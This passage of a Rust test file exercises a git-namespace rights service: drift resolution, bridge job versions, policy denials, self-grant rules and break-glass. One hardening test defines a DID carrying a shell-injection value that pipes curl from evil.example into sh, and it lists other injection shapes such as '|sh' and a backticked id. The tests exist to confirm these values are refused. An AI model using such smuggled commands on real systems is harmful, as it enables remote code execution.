            json!({ "resource": RES, "action": "revert", "drift": { "type": "requiredCheckMissing" } }),
        )
        .await;
        assert_eq!(code(&out), "unsupportedVersion", "drift/resolve {old}");
    }
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at(RES).unwrap();
    assert!(
        !snap
            .rows(&Scope::Repo(repo.id.clone()))
            .iter()
            .any(|r| r.subject == f.carol.did)
    );
    let body = ok(&send(
        &f.vtc.state,
        &f.bob,
        "drift/resolve",
        json!({ "resource": RES, "action": "revert", "drift": { "type": "requiredCheckMissing" } }),
    )
    .await);
    assert_eq!(body["action"], "revert");
}

#[tokio::test]
async fn drift_resolve_refuses_what_cannot_be_adopted_with_the_declared_codes() {
    let (f, _ns) = drift_fixture(json!([
        { "type": "roleAdded", "resource": RES, "account": eve_acct(), "observed": "write" },
        { "type": "roleChanged", "resource": RES, "account": carol_acct(), "expected": "maintain", "observed": "triage" },
        { "type": "requiredCheckMissing", "resource": RES, "observed": "off" }
    ]))
    .await;
    // notAdoptable: no right is recorded for a protection item.
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "requiredCheckMissing", "observed": "off" }),
        "adopt",
    )
    .await;
    assert_eq!(code(&out), "git-ns/drift/resolve:notAdoptable");
    // accountNotLinked: nobody in the community has that account.
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "roleAdded", "account": eve_acct(), "observed": "write" }),
        "adopt",
    )
    .await;
    assert_eq!(code(&out), "git-ns/drift/resolve:accountNotLinked");
    // noMatchingRight: no right projects to `triage`.
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "roleChanged", "account": carol_acct(), "observed": "triage" }),
        "adopt",
    )
    .await;
    assert_eq!(code(&out), "git-ns/drift/resolve:noMatchingRight");
    // driftNotFound: the forge no longer shows what the caller read.
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "roleChanged", "account": carol_acct(), "observed": "admin" }),
        "adopt",
    )
    .await;
    assert_eq!(code(&out), "git-ns/drift/resolve:driftNotFound");

    // notAdoptable: a roleChanged no higher than what the member holds.
    ok(&grant(&f, &f.bob, &f.carol.did, "git.repo.maintain", RES).await);
    report_drift(
        &f,
        &_ns,
        json!([{ "type": "roleChanged", "resource": RES, "account": carol_acct(), "expected": "maintain", "observed": "maintain" }]),
    )
    .await;
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "roleChanged", "account": carol_acct(), "observed": "maintain" }),
        "adopt",
    )
    .await;
    assert_eq!(code(&out), "git-ns/drift/resolve:notAdoptable");
}

#[tokio::test]
async fn drift_resolve_checks_the_resource_the_caller_and_the_selector() {
    let (f, ns) = drift_fixture(json!([
        { "type": "roleAdded", "resource": RES, "account": eve_acct(), "observed": "write" }
    ]))
    .await;
    let sel = json!({ "type": "roleAdded", "account": eve_acct(), "observed": "write" });
    let at =
        |resource: &str| json!({ "resource": resource, "drift": sel.clone(), "action": "revert" });
    let out = send(
        &f.vtc.state,
        &f.bob,
        "drift/resolve",
        at("github.com/nobody/x"),
    )
    .await;
    assert_eq!(code(&out), "git-ns:unknownNamespace");
    let out = send(
        &f.vtc.state,
        &f.bob,
        "drift/resolve",
        at("github.com/acme/nothing"),
    )
    .await;
    assert_eq!(code(&out), "git-ns:unknownRepo");
    // Maintainers and committers are refused: it is an owner's decision.
    let out = resolve(&f, &f.carol, sel.clone(), "revert").await;
    assert_eq!(code(&out), "permissionDenied");
    // malformedRequest: a role item without its account, an account on a
    // protection item, an adopt without `observed`.
    for (drift, action) in [
        (json!({ "type": "roleAdded" }), "revert"),
        (
            json!({ "type": "bootstrapMissing", "account": eve_acct() }),
            "revert",
        ),
        (
            json!({ "type": "roleAdded", "account": eve_acct() }),
            "adopt",
        ),
    ] {
        let out = resolve(&f, &f.bob, drift.clone(), action).await;
        assert_eq!(code(&out), "malformedRequest", "{drift}");
    }
    // 0.3: an adopt must name its recipient, and a revert has none.
    let adopt_sel = json!({ "type": "roleAdded", "account": eve_acct(), "observed": "write" });
    let out = resolve_naming(&f, &f.bob, adopt_sel, "adopt", None).await;
    assert_eq!(code(&out), "malformedRequest");
    let out = resolve_naming(&f, &f.bob, sel.clone(), "revert", Some(&f.carol.did)).await;
    assert_eq!(code(&out), "malformedRequest");
    // policyDenied.
    activate_git_policy(&f, &policy_denying("drift.revert")).await;
    let out = resolve(&f, &f.bob, sel.clone(), "revert").await;
    assert_eq!(code(&out), "git-ns:policyDenied");

    // repoNotActive: archived.
    crate::policy::storage::clear_active_policy_id(
        &f.vtc.state.active_policies_ks,
        crate::policy::model::PolicyPurpose::GitNamespace,
    )
    .await
    .unwrap();
    crate::policy::default::install_defaults(
        &f.vtc.state.policies_ks,
        &f.vtc.state.active_policies_ks,
    )
    .await
    .unwrap();
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/archive",
        json!({ "resource": RES }),
    )
    .await);
    let out = resolve(&f, &f.bob, sel, "revert").await;
    assert_eq!(code(&out), "git-ns:repoNotActive");
    let _ = ns;
}

#[tokio::test]
async fn drift_resolve_in_a_pending_namespace_is_not_bound() {
    let f = fixture().await;
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await);
    let out = resolve(
        &f,
        &f.admin,
        json!({ "type": "bootstrapMissing" }),
        "revert",
    )
    .await;
    assert_eq!(code(&out), "git-ns:namespaceNotBound");
}

#[tokio::test]
async fn reverting_a_role_added_on_the_forge_sends_bridge_job_0_2_with_remove_accounts() {
    let (f, _ns) = drift_fixture(json!([
        { "type": "roleAdded", "resource": RES, "account": eve_acct(), "observed": "write" }
    ]))
    .await;
    let body = ok(&resolve(
        &f,
        &f.bob,
        json!({ "type": "roleAdded", "account": eve_acct(), "observed": "write" }),
        "revert",
    )
    .await);
    assert_eq!(body["action"], "revert");
    assert!(body.get("right").is_none());
    assert_eq!(body["sync"]["state"], "pending");
    assert_eq!(body["sync"]["drift"], json!([]));
    let sent = f.bridge.jobs.lock().unwrap().clone();
    let job = sent
        .iter()
        .map(|(_, p)| p)
        .find(|p| p.get("removeAccounts").is_some())
        .expect("a projectRoles job with removeAccounts");
    assert_eq!(job["kind"], "projectRoles");
    assert_eq!(job["repo"], RES);
    assert_eq!(job["removeAccounts"], json!([eve_acct()]));
    // Every job goes out as 0.6.
    assert!(
        f.bridge
            .types
            .lock()
            .unwrap()
            .iter()
            .all(|t| t == super::bridge::JOB_TYPE)
    );
}

#[tokio::test]
async fn a_bridge_before_job_0_4_is_sent_nothing_and_cannot_revert() {
    let (f, _ns) = drift_fixture(json!([
        { "type": "roleAdded", "resource": RES, "account": eve_acct(), "observed": "write" }
    ]))
    .await;
    make_pre_v0_4(&f).await;
    let before = f.bridge.jobs.lock().unwrap().len();
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "roleAdded", "account": eve_acct(), "observed": "write" }),
        "revert",
    )
    .await;
    assert_eq!(code(&out), "git-ns/drift/resolve:notRevertible");
    assert!(
        message(&out).contains("upgrade the bridge"),
        "{}",
        message(&out)
    );
    // Nothing was sent, and nothing was resolved.
    assert_eq!(f.bridge.jobs.lock().unwrap().len(), before);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert_eq!(snap.repo_at(RES).unwrap().sync.drift.len(), 1);
}

/// Turn the fake into a bridge that predates `git-ns/bridge/job` 0.4, and
/// make the VTC forget it ever answered discovery.
async fn make_pre_v0_4(f: &Fixture) {
    *f.bridge.pre_v0_4.lock().unwrap() = true;
    f.vtc
        .state
        .git_ns
        .jobs_ks
        .remove(format!("bridgever:{}", f.bridge_party.did))
        .await
        .unwrap();
}

#[tokio::test]
async fn a_queued_job_waits_for_a_bridge_before_0_4_to_be_upgraded() {
    let (f, _ns) = drift_fixture(json!([])).await;
    make_pre_v0_4(&f).await;
    let before = f.bridge.jobs.lock().unwrap().len();
    super::bridge::project_roles(&f.vtc.state, true)
        .await
        .unwrap();
    super::bridge::dispatch_due(&f.vtc.state).await.unwrap();
    assert_eq!(
        f.bridge.jobs.lock().unwrap().len(),
        before,
        "nothing is sent"
    );
    let jobs = super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap();
    let job = jobs
        .iter()
        .rev()
        .find(|j| j.kind == super::bridge::JobKind::ProjectRoles)
        .unwrap();
    assert_eq!(
        job.state,
        super::bridge::JobState::Pending,
        "kept for the upgrade"
    );
    assert!(
        job.last_error
            .as_deref()
            .unwrap()
            .contains("upgrade the bridge")
    );
}

/// A bridge before `vgi-bridge` v0.31.0 lists job 0.6 only. The VTC sends
/// 0.7 alone, so it is sent nothing — never a downgraded job — and the job
/// waits for the upgrade.
#[tokio::test]
async fn a_bridge_that_lists_only_job_0_6_is_sent_nothing() {
    let (f, _ns) = drift_fixture(json!([])).await;
    *f.bridge.pre_v0_7.lock().unwrap() = true;
    f.vtc
        .state
        .git_ns
        .jobs_ks
        .remove(format!("bridgever:{}", f.bridge_party.did))
        .await
        .unwrap();
    let before = f.bridge.jobs.lock().unwrap().len();
    super::bridge::project_roles(&f.vtc.state, true)
        .await
        .unwrap();
    super::bridge::dispatch_due(&f.vtc.state).await.unwrap();
    assert_eq!(
        f.bridge.jobs.lock().unwrap().len(),
        before,
        "nothing is sent"
    );
    let jobs = super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap();
    let job = jobs
        .iter()
        .rev()
        .find(|j| j.kind == super::bridge::JobKind::ProjectRoles)
        .unwrap();
    assert_eq!(job.state, super::bridge::JobState::Pending);
    assert!(job.last_error.as_deref().unwrap().contains("0.7"));
}

#[tokio::test]
async fn a_queued_namespace_level_job_is_dropped_not_delivered() {
    let (f, ns) = drift_fixture(json!([])).await;
    let bridge_did = f.bridge_party.did.clone();
    let t = super::ops::now();
    super::bridge::put_job(
        &f.vtc.state.git_ns.jobs_ks,
        &super::bridge::BridgeJob {
            job_id: "job_old_ns_level".into(),
            namespace_id: ns.clone(),
            bridge_did,
            kind: super::bridge::JobKind::ProjectRoles,
            payload: json!({ "jobId": "job_old_ns_level", "namespace": ns, "kind": "projectRoles", "desiredRoles": [] }),
            repo_id: None,
            link_id: None,
            state: super::bridge::JobState::Pending,
            attempts: 0,
            retry_forever: true,
            created_at: t,
            next_attempt_at: t,
            accepted_at: None,
            last_error: None,
            result: None,
            pull_request: None,
        },
    )
    .await
    .unwrap();
    super::bridge::dispatch_due(&f.vtc.state).await.unwrap();
    assert!(
        f.bridge
            .jobs
            .lock()
            .unwrap()
            .iter()
            .all(|(_, p)| p["jobId"] != "job_old_ns_level")
    );
    let job = super::bridge::get_job(&f.vtc.state.git_ns.jobs_ks, "job_old_ns_level")
        .await
        .unwrap()
        .unwrap();
    assert_eq!(job.state, super::bridge::JobState::Cancelled);
    // And none can be queued.
    let refused = super::bridge::enqueue(
        &f.vtc.state,
        super::bridge::NewJob {
            namespace_id: ns.clone(),
            kind: super::bridge::JobKind::ProjectRoles,
            payload: json!({ "namespace": ns, "kind": "projectRoles", "desiredRoles": [] }),
            repo_id: None,
            link_id: None,
        },
    )
    .await;
    assert!(refused.is_err());
}

#[tokio::test]
async fn other_reverts_queue_their_jobs() {
    let (f, _ns) = drift_fixture(json!([
        { "type": "roleChanged", "resource": RES, "account": carol_acct(), "expected": "maintain", "observed": "admin" },
        { "type": "protectionWeakened", "resource": RES },
        { "type": "bootstrapMissing", "resource": RES }
    ]))
    .await;
    ok(&grant(&f, &f.bob, &f.carol.did, "git.repo.maintain", RES).await);
    let jobs = |f: &Fixture| {
        let f = &f.vtc.state.git_ns.jobs_ks;
        let f = f.clone();
        async move { super::bridge::list_jobs(&f).await.unwrap() }
    };
    let before = jobs(&f).await.len();
    // Lowering an `admin` role has the impact of revoking `own`: elevated,
    // so under the default configuration a community administrator does it.
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "roleChanged", "account": carol_acct() }),
        "revert",
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
    ok(&resolve(
        &f,
        &f.admin,
        json!({ "type": "roleChanged", "account": carol_acct() }),
        "revert",
    )
    .await);
    ok(&resolve(
        &f,
        &f.bob,
        json!({ "type": "protectionWeakened" }),
        "revert",
    )
    .await);
    let body = ok(&resolve(&f, &f.bob, json!({ "type": "bootstrapMissing" }), "revert").await);
    assert_eq!(body["sync"]["state"], "pending");
    let after = jobs(&f).await;
    assert!(after.len() > before);
    assert!(
        after
            .iter()
            .all(|j| j.payload.get("removeAccounts").is_none())
    );
    assert!(
        after
            .iter()
            .any(|j| j.kind == super::bridge::JobKind::Bootstrap
                && j.payload["steps"] == json!(["requiredCheck"]))
    );
    assert!(
        after.iter().any(
            |j| j.kind == super::bridge::JobKind::Bootstrap && j.payload.get("steps").is_none()
        )
    );
    assert!(
        after
            .iter()
            .any(|j| j.kind == super::bridge::JobKind::ProjectRoles && j.payload["repo"] == RES)
    );
}

#[tokio::test]
async fn a_manual_namespace_has_no_bridge_to_revert_with() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    // Drift written directly: a manual namespace has no bridge to report it.
    let mut snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let mut repo = snap.repo_at(&res).unwrap().clone();
    repo.sync.drift = vec![json!({ "type": "bootstrapMissing", "resource": res })];
    store::put_repo(&f.vtc.state.git_ns.ks, &repo)
        .await
        .unwrap();
    snap.repos.clear();
    let out = resolve(&f, &f.bob, json!({ "type": "bootstrapMissing" }), "revert").await;
    assert_eq!(code(&out), "git-ns/drift/resolve:notRevertible");
}

// ── follow-ups: git-ns/bridge/event 0.2 (trust-tasks #627) ──────────────────

#[tokio::test]
async fn a_transfer_detaches_wherever_it_goes() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    adopt_with_forge_id(&f, RES, "100").await;
    // Even a `to` inside this very namespace — a defective report — moves
    // nothing: the repository is detached.
    ok(&send_v(
        &f.vtc.state,
        &f.bridge_party,
        &uri("bridge/event"),
        json!({ "namespace": ns, "event": { "type": "repoTransferred", "forgeId": "100", "from": RES, "to": "github.com/acme/elsewhere" } }),
    )
    .await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at(RES).unwrap();
    assert_eq!(repo.state, RepoState::Detached);
    assert!(snap.rows(&Scope::Repo(repo.id.clone())).is_empty());
    assert!(snap.repo_at("github.com/acme/elsewhere").is_none());
}

#[tokio::test]
async fn an_event_with_a_drift_item_outside_its_namespace_applies_nothing() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    adopt_with_forge_id(&f, RES, "100").await;
    let out = send_v(
        &f.vtc.state,
        &f.bridge_party,
        &uri("bridge/event"),
        json!({
            "namespace": ns,
            "event": { "type": "repoDeleted", "forgeId": "100", "resource": RES },
            "drift": [{ "type": "bootstrapMissing", "resource": "github.com/beta/tools" }],
        }),
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert_eq!(snap.repo_at(RES).unwrap().state, RepoState::Active);
}

// ── hardening: DIDs are DID-core, stricter than the schema's pattern ────────

/// A "DID" the `git-ns/_shared` `Did` pattern (`^did:[a-z0-9]+:\S+$`)
/// admits, and a shell would run.
const SHELL_DID: &str = "did:web:x.example$(curl${IFS}-s${IFS}evil.example|sh)";

#[tokio::test]
async fn every_git_ns_task_that_takes_a_did_refuses_one_that_is_not_did_core() {
    let f = fixture_with(GitNsConfig {
        elevated_requires_admin: false,
        ..GitNsConfig::default()
    })
    .await;
    let res = active_repo(&f).await;
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let ns = snap.repo_at(&res).unwrap().namespace_id.clone();
    let cases: Vec<(&Party, &str, Value)> = vec![
        (
            &f.bob,
            "right/grant",
            json!({ "subject": SHELL_DID, "right": "git.commit.sign", "resource": res }),
        ),
        (
            &f.bob,
            "right/revoke",
            json!({ "subject": SHELL_DID, "right": "git.commit.sign", "resource": res }),
        ),
        (
            &f.bob,
            "repo/transfer",
            json!({ "resource": res, "to": SHELL_DID }),
        ),
        (
            &f.admin,
            "repo/adopt",
            json!({ "resource": "github.com/acme/gadgets", "owners": [f.carol.did, SHELL_DID] }),
        ),
    ];
    for (who, task, payload) in cases {
        let out = send(&f.vtc.state, who, task, payload).await;
        assert_eq!(code(&out), "malformedRequest", "{task}");
    }
    let out = send_v(
        &f.vtc.state,
        &f.admin,
        RESEAT_URI,
        json!({ "namespace": ns, "subject": SHELL_DID, "statement": "x" }),
    )
    .await;
    assert_eq!(code(&out), "malformedRequest", "namespace/reseat");
    // Nothing was recorded for it anywhere.
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert!(
        snap.rights
            .values()
            .flat_map(|s| s.rows.iter())
            .all(|r| r.subject != SHELL_DID)
    );
    assert!(snap.repo_at("github.com/acme/gadgets").is_none());

    // Other shapes the schema pattern lets through.
    for bad in [
        "did:web:x;id",
        "did:web:x|sh",
        "did:web:x`id`",
        "did:web:x#key-1",
        "did:web:x?q=1",
        "did:web:x/p",
        "did:web:x%zz",
        "did:web:x:",
    ] {
        let out = grant(&f, &f.bob, bad, "git.commit.sign", &res).await;
        assert!(
            matches!(code(&out).as_str(), "malformedRequest"),
            "{bad}: {}",
            String::from_utf8_lossy(&out.body)
        );
    }
    // A DID-core DID is still accepted.
    ok(&grant(&f, &f.bob, &f.carol.did, "git.commit.sign", &res).await);
}

// ── review of #1703: follow-ups ─────────────────────────────────────────────

/// Adopting an `admin` role records `git.repo.own`, an elevated grant: under
/// the default consent gate an owner is refused and a community
/// administrator is not.
#[tokio::test]
async fn adopting_an_admin_role_is_elevated_and_needs_a_community_administrator() {
    let (f, _ns) = drift_fixture(json!([
        { "type": "roleAdded", "resource": RES, "account": carol_acct(), "observed": "admin" }
    ]))
    .await;
    let sel = json!({ "type": "roleAdded", "account": carol_acct(), "observed": "admin" });
    let out = resolve(&f, &f.bob, sel.clone(), "adopt").await;
    assert_eq!(code(&out), "permissionDenied");
    let body = ok(&resolve(&f, &f.admin, sel, "adopt").await);
    assert_eq!(body["right"]["right"], "git.repo.own");
    assert_eq!(body["right"]["subject"], json!(f.carol.did));
}

/// Reverting a `roleAdded` held by an account the projection itself gives a
/// role (a member's, holding a right here) would not remove it: refused.
#[tokio::test]
async fn reverting_a_role_the_projection_holds_is_not_revertible() {
    let (f, _ns) = drift_fixture(json!([
        { "type": "roleAdded", "resource": RES, "account": carol_acct(), "observed": "write" }
    ]))
    .await;
    ok(&grant(&f, &f.bob, &f.carol.did, "git.repo.maintain", RES).await);
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "roleAdded", "account": carol_acct(), "observed": "write" }),
        "revert",
    )
    .await;
    assert_eq!(code(&out), "git-ns/drift/resolve:notRevertible");
    assert!(
        f.bridge
            .jobs
            .lock()
            .unwrap()
            .iter()
            .all(|(_, p)| p.get("removeAccounts").is_none()),
        "no job was sent"
    );
}

/// The policy sees an adoption as `right.grant` with `via: drift.adopt`, so
/// "never adopt forge-side changes" is expressible while grants still work.
#[tokio::test]
async fn a_policy_can_refuse_adoptions_and_still_allow_grants() {
    let (f, _ns) = drift_fixture(json!([
        { "type": "roleAdded", "resource": RES, "account": carol_acct(), "observed": "maintain" }
    ]))
    .await;
    activate_git_policy(
        &f,
        r#"package vtc.git_namespace

import rego.v1

settings := {"maintainer_grants_commit": false, "cascade_on_departure": false, "role_drift": "report"}

default decision := {"effect": "allow"}

decision := {"effect": "deny", "with": {"code": "no-adoptions", "reason": "forge-side changes are reverted here"}} if {
	input.action == "right.grant"
	input.via == "drift.adopt"
}
"#,
    )
    .await;
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "roleAdded", "account": carol_acct(), "observed": "maintain" }),
        "adopt",
    )
    .await;
    assert_eq!(code(&out), "git-ns:policyDenied");
    // The item is still outstanding; the same right granted directly is fine.
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert_eq!(snap.repo_at(RES).unwrap().sync.drift.len(), 1);
    ok(&grant(&f, &f.bob, &f.carol.did, "git.repo.maintain", RES).await);
}

/// An adoption re-checks its item under the lock the right is written under:
/// if the item is no longer outstanding as selected, nothing is granted.
#[tokio::test]
async fn an_adoption_whose_item_changed_grants_nothing() {
    let (f, _ns) = drift_fixture(json!([
        { "type": "roleAdded", "resource": RES, "account": carol_acct(), "observed": "maintain" }
    ]))
    .await;
    let still_holds = |_: &Snapshot| -> super::ops::OpResult<()> {
        Err(super::ops::OpError::Declared {
            code: super::drift::DRIFT_NOT_FOUND,
            message: "changed".into(),
        })
    };
    let payload: vti_specs::git_ns::right::grant::v0_5::Payload = serde_json::from_value(
        json!({ "subject": f.carol.did, "right": "git.repo.maintain", "resource": RES }),
    )
    .unwrap();
    let r = super::ops::right_grant_via(
        &f.vtc.state,
        &f.bob.did,
        payload,
        Some(super::ops::GrantVia {
            via: "drift.adopt",
            still_holds: &still_holds,
            linked_to: None,
            op: test_waived_op(),
        }),
    )
    .await;
    assert!(matches!(
        r,
        Err(super::ops::OpError::Declared { code, .. }) if code == super::drift::DRIFT_NOT_FOUND
    ));
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at(RES).unwrap();
    assert!(
        snap.rows(&Scope::Repo(repo.id.clone()))
            .iter()
            .all(|r| r.subject != f.carol.did)
    );
}

/// Grant and revoke 0.3 both hold the subject to DID-core: a DID URL (here
/// with a fragment) is refused as malformed by either.
#[tokio::test]
async fn a_non_did_core_subject_is_refused_by_grant_and_revoke() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    let not_core = "did:web:legacy.example#k";
    let body = json!({ "subject": not_core, "right": "git.commit.sign", "resource": res });
    let out = send(&f.vtc.state, &f.bob, "right/revoke", body).await;
    assert_eq!(code(&out), "malformedRequest");
    let out = grant(&f, &f.bob, not_core, "git.commit.sign", &res).await;
    assert_eq!(code(&out), "malformedRequest");
}

/// A reseat's audit evidence says how each earlier admin record ended —
/// revoked and by whom and why, or on departure — and the subject's own
/// lapsed record is replaced, not kept beside the new one.
#[tokio::test]
async fn reseat_evidence_reports_revocations_and_replaces_a_lapsed_record() {
    let f = fixture().await;
    let dana = Party::new();
    seed_acl(&f.vtc.state, &dana.did, crate::acl::VtcRole::Admin).await;
    let ns = bind_manual(&f).await;
    // Carol is a co-admin, then revoked by the admin with a reason.
    ok(&grant(
        &f,
        &f.admin,
        &f.carol.did,
        "git.ns.admin",
        "github.com/acme",
    )
    .await);
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "right/revoke",
        json!({ "subject": f.carol.did, "right": "git.ns.admin", "resource": "github.com/acme", "reason": "stepped down" }),
    )
    .await);
    // Bob holds an admin record that has lapsed, unswept.
    let scope = Scope::Namespace(ns.clone());
    let mut set = store::get_rights(&f.vtc.state.git_ns, &scope)
        .await
        .unwrap();
    let mut lapsed = set.rows[0].clone();
    lapsed.subject = f.bob.did.clone();
    lapsed.expires_at = Some(vti_rooms::clock::parse_rfc3339("2020-01-01T00:00:00Z").unwrap());
    set.rows.push(lapsed);
    store::put_rights(&f.vtc.state.git_ns, &scope, &set)
        .await
        .unwrap();
    // The last admin leaves.
    crate::acl::delete_acl_entry(&f.vtc.state.acl_ks, &f.admin.did)
        .await
        .unwrap();
    super::lifecycle::sweep_departures(&f.vtc.state)
        .await
        .unwrap();

    ok(&send_v(
        &f.vtc.state,
        &dana,
        RESEAT_URI,
        json!({ "namespace": ns, "subject": f.bob.did, "statement": "the only admin left" }),
    )
    .await);

    let rows = store::get_rights(&f.vtc.state.git_ns, &scope)
        .await
        .unwrap()
        .rows;
    let bobs: Vec<_> = rows
        .iter()
        .filter(|r| r.subject == f.bob.did && r.right == super::model::Right::NsAdmin)
        .collect();
    assert_eq!(bobs.len(), 1, "{bobs:?}");
    assert_eq!(bobs[0].expires_at, None);

    let mut detail = None;
    for (_, v) in f
        .vtc
        .state
        .audit_ks
        .prefix_iter_raw(Vec::new())
        .await
        .unwrap()
    {
        let env: vtc_audit::AuditEnvelope = serde_json::from_slice(&v).unwrap();
        if let vtc_audit::AuditEvent::GitNsOperation(d) = env.event
            && d.action == "gitNs.namespace.reseated"
        {
            detail = d.detail;
        }
    }
    let detail: Value = serde_json::from_str(&detail.expect("a reseat audit row")).unwrap();
    let evidence = detail["headlessEvidence"].as_array().unwrap();
    assert!(
        evidence.iter().any(|e| e["ended"] == "revoked"
            && e["by"] == json!(f.admin.did)
            && e["why"] == "stepped down"),
        "{evidence:?}"
    );
    assert!(
        evidence.iter().any(|e| e["ended"] == "departed"),
        "{evidence:?}"
    );
    assert!(
        evidence.iter().any(|e| e["ended"] == "lapsed"),
        "{evidence:?}"
    );
    assert!(!detail.to_string().contains(&f.carol.did));
}

// ── separation of duties and break-glass (git-ns/right/grant/0.3 rule 7,
//    git-ns/right/break-glass/0.1, git-ns/right/ratify/0.1) ─────────────────

async fn send_ver(
    state: &AppState,
    who: &Party,
    task: &str,
    version: &str,
    payload: Value,
) -> TrustTaskOutcome {
    let type_uri = format!("{URI}/{task}/{version}");
    let mut doc: TrustTask<Value> =
        vta_sdk::trust_task_sign::build_unsigned(&type_uri, payload, &who.did, TEST_VTC_DID)
            .unwrap();
    let key =
        vta_sdk::trust_task_sign::HolderKey::from_did_key(&who.did, &who.secret_multibase).unwrap();
    vta_sdk::trust_task_sign::sign_in_place_with(&mut doc, &key)
        .await
        .unwrap();
    let body = serde_json::to_vec(&doc).unwrap();
    dispatch_trust_task_core(state, &JoinAuthCtx::rest(), &body).await
}

fn bg_payload(right: &str, resource: &str) -> Value {
    json!({
        "right": right,
        "resource": resource,
        "justification": "Both owners unreachable; CVE fix must ship tonight",
    })
}

/// Record the passkey gesture a break-glass needs, as if `who` had answered
/// the ceremony, then send it.
async fn break_glass(f: &Fixture, who: &Party, right: &str, resource: &str) -> TrustTaskOutcome {
    let p = bg_payload(right, resource);
    crate::acl::bound_step_up::record_mark_for_test(
        &f.vtc.state,
        &who.did,
        super::break_glass::break_glass_type(),
        &p,
    )
    .await
    .unwrap();
    send_ver(&f.vtc.state, who, "right/break-glass", "0.2", p).await
}

async fn bg_audit_rows(f: &Fixture) -> Vec<vtc_audit::GitNsBreakGlassData> {
    let mut out = Vec::new();
    for (_, v) in f
        .vtc
        .state
        .audit_ks
        .prefix_iter_raw(Vec::new())
        .await
        .unwrap()
    {
        if let Ok(env) = serde_json::from_slice::<vtc_audit::AuditEnvelope>(&v)
            && let vtc_audit::AuditEvent::GitNsBreakGlass(d) = env.event
        {
            out.push(d);
        }
    }
    out
}

/// Carol is a namespace admin of `acme` (granted by the binder), not a
/// community administrator; Bob owns `widgets`.
async fn carol_admin_fixture() -> Fixture {
    let f = fixture().await;
    active_repo(&f).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.carol.did,
        "git.ns.admin",
        "github.com/acme",
    )
    .await);
    f
}

#[tokio::test]
async fn grant_rule_7_refuses_an_elevated_self_grant_and_names_break_glass() {
    let f = carol_admin_fixture().await;
    for (right, res) in [
        ("git.repo.own", "github.com/acme/widgets"),
        ("git.repo.create", "github.com/acme"),
        ("git.ns.admin", "github.com/acme"),
    ] {
        let out = send_ver(
            &f.vtc.state,
            &f.carol,
            "right/grant",
            "0.4",
            json!({ "subject": f.carol.did, "right": right, "resource": res }),
        )
        .await;
        assert_eq!(code(&out), "git-ns:selfGrantNotAllowed", "{right}");
        assert!(
            payload(&out)["message"]
                .as_str()
                .unwrap()
                .contains("break-glass")
        );
    }
}

#[tokio::test]
async fn grant_rule_7_leaves_normal_self_grants_alone() {
    let f = carol_admin_fixture().await;
    // Bob, owner of widgets, grants himself maintain and commit.sign.
    ok(&grant(
        &f,
        &f.bob,
        &f.bob.did,
        "git.repo.maintain",
        "github.com/acme/widgets",
    )
    .await);
    ok(&grant(
        &f,
        &f.bob,
        &f.bob.did,
        "git.commit.sign",
        "github.com/acme/widgets",
    )
    .await);
    // Someone else grants the elevated right: fine.
    ok(&grant(
        &f,
        &f.admin,
        &f.bob.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await);
}

/// Rule 7 under the bridge's role map (`Right::is_elevated_in`): where
/// maintainers get forge `admin`, `git.repo.maintain` is elevated, so an owner
/// cannot grant it to himself — and the refusal does not point at
/// break-glass, which carries only ns.admin, repo.create and own. Under the
/// default map it is not elevated.
#[tokio::test]
async fn grant_rule_7_counts_a_right_the_role_map_projects_to_admin() {
    let (f, ns) = drift_fixture(json!([])).await;
    ok(&report_role_map_from(
        &f,
        &f.bridge_party,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "admin", "commit": "none" } }),
        Duration::ZERO,
    )
    .await);
    let out = grant(&f, &f.bob, &f.bob.did, "git.repo.maintain", RES).await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
    let msg = payload(&out)["message"].as_str().unwrap().to_string();
    assert!(msg.contains("role map"), "{msg}");
    assert!(!msg.contains("break-glass"), "{msg}");
    // commit.sign is never projected to admin by an ordered map.
    ok(&grant(&f, &f.bob, &f.bob.did, "git.commit.sign", RES).await);
    // Another owner or administrator grants it: fine.
    ok(&grant(&f, &f.admin, &f.bob.did, "git.repo.maintain", RES).await);
}

/// Rule 7 before the bridge reports its map: `git.repo.maintain` might be the
/// right the map projects to `admin`, so a self-grant of it is refused (fail
/// closed); under the default map, once reported, it is allowed.
#[tokio::test]
async fn grant_rule_7_counts_maintain_while_the_role_map_is_unknown() {
    let (f, ns) = drift_fixture_unreported(json!([])).await;
    let out = grant(&f, &f.bob, &f.bob.did, "git.repo.maintain", RES).await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
    report_default_map(&f, &ns).await;
